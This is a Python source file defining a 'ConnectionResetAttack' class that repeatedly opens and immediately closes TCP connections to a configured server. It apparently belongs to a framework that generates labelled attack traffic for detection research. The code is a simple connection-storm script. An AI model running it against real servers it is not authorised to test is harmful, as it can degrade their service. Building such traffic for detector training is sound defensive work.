import socket
import time
from attacks.core.base_attack import Attack


class ConnectionResetAttack(Attack):
    """
    Rapidly opens and closes TCP connections to the server.
    Spikes the `reconnection_count` cyber feature.
    """

    def _run(self) -> None:
        cfg = self.config_manager.get("connectionreset", {})
        duration = cfg.get("duration_sec", 60)
        interval = cfg.get("interval_ms", 100) / 1000.0

        target_ip = self.config_manager.get("server_ip", "127.0.0.1")
        target_port = self.config_manager.get("server_port", 9000)

        self.logger.info(f"Starting Connection Reset storm against {target_ip}:{target_port}")
        self._write_label("ConnectionResetAttack")

        start_time = time.time()
        count = 0

        try:
            while time.time() - start_time < duration:
                try:
                    # Open connection
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1.0)
                    s.connect((target_ip, target_port))
                    
                    # Immediately close it (RST / FIN)
                    s.close()
                    count += 1
                except Exception:
                    pass
                
                time.sleep(interval)
        finally:
            self._clear_label()
            self.logger.info(f"Connection Reset complete. Cycled {count} times.")
